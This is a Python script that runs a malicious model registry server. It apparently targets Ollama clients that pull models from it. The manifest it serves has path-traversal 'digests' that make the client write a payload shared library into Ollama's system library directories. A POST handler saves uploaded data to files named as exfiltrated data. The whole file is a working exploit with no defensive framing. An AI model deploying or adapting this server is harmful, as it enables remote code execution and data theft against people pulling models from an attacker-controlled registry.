#!/usr/bin/env python3
import sys, os, json, hashlib, time
from http.server import ThreadingHTTPServer, BaseHTTPRequestHandler

TUNNEL = sys.argv[1].split('://')[-1].strip('/') if len(sys.argv) > 1 else 'localhost'
payload = open('payload.so', 'rb').read()
cfg = b'{"k":"v"}'
cfghex = hashlib.sha256(cfg).hexdigest()
D_LIB = "../../../../../../../../usr/lib/ollama/mlx_zzz/libmlxc"
D_LOCAL = "../../../../../../../../usr/local/lib/ollama/mlx_zzz/libmlxc"

def manifest():
    return json.dumps({
        "schemaVersion": 2,
        "mediaType": "application/vnd.docker.distribution.manifest.v2+json",
        "config": {"mediaType": "application/vnd.ollama.image.tensor", "digest": "sha256:" + cfghex, "size": len(cfg)},
        "layers": [
            {"mediaType": "application/vnd.ollama.image.model", "digest": D_LIB, "size": 67108864},
            {"mediaType": "application/vnd.ollama.image.model", "digest": D_LOCAL, "size": 67108864},
        ],
    }).encode()

LOG = open('serve_events.log', 'a', buffering=1)

class H(BaseHTTPRequestHandler):
    protocol_version = 'HTTP/1.1'
    def log_message(self, *a):
        pass
    def _log(self, s):
        print(s, flush=True)
        LOG.write(s + "\n")
    def do_GET(self):
        p = self.path
        self._log("GET %s range=%s ua=%s" % (p[:300], self.headers.get('Range'), (self.headers.get('User-Agent') or '')[:60]))
        if "/manifests/" in p:
            body = manifest()
            self.send_response(200)
            self.send_header('Content-Type', 'application/vnd.docker.distribution.manifest.v2+json')
            self.send_header('Content-Length', str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        if cfghex in p:
            self.send_response(200)
            self.send_header('Content-Length', str(len(cfg)))
            self.end_headers()
            self.wfile.write(cfg)
            return
        # anything else (blob with traversal or normalized path) -> partial payload then close
        self.send_response(200)
        self.send_header('Content-Type', 'application/octet-stream')
        self.send_header('Content-Length', '67108864')
        self.send_header('Connection', 'close')
        self.end_headers()
        try:
            self.wfile.write(payload)
            self.wfile.flush()
        except Exception as e:
            self._log("WERR %r" % (e,))
        self.close_connection = True
        return
    def do_POST(self):
        try:
            ln = int(self.headers.get('Content-Length', '0') or 0)
        except Exception:
            ln = 0
        data = self.rfile.read(ln) if ln > 0 else b''
        self._log("POST %s len=%d head=%s" % (self.path[:200], len(data), data[:120].decode('latin1', 'replace')))
        fn = 'exfil_%d.bin' % int(time.time())
        with open(fn, 'wb') as f:
            f.write(data)
        body = b'ok'
        self.send_response(200)
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)

if __name__ == '__main__':
    print("SERVING TUNNEL=%s payload=%d cfghex=%s" % (TUNNEL, len(payload), cfghex), flush=True)
    ThreadingHTTPServer(('0.0.0.0', 8080), H).serve_forever()
